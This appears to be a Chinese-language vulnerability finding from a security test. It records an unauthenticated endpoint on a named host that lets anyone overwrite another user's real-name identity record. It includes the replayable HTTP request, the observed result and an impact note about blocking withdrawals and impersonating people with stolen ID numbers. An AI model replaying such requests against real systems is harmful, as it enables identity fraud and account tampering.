# changeRealName 匿名越权覆盖

## 请求（实测原文）
```
POST /api/v1/user/changeRealName HTTP/1.1
Host: www.d58w7h4zsjdj.cyou
Content-Type: application/json
User-Agent: <Chrome 131 桌面串>

{"user_id":26518,"real_name":"CrossOverwriteBy26510","id_card":"320102198805051235"}
```
无 Cookie、无 Authorization、无 CSRF token。

## 回显
HTTP 200 + 成功信封；随后 `GET /api/v1/user/detail/26518/` 的 `real_name`
已变为 `CrossOverwriteBy26510`。

## 双账号对照（避免碰真实用户）
- 自建 26510（手机号 13100000099）、26518（13100000098）；
- 由 26510 的名字发起对 26518 的改写，2/2 成立；
- 再反向改写同样成立 ⇒ 既不是「只能改自己」，也不是脏数据巧合。

## 影响
实名信息是提现/开卡/风控的唯一身份锚点：可把他人实名改成任意值（拒绝服务其提现），
也可把自己的实名改成他人（配合 kb#29148 的身份证号做冒名）。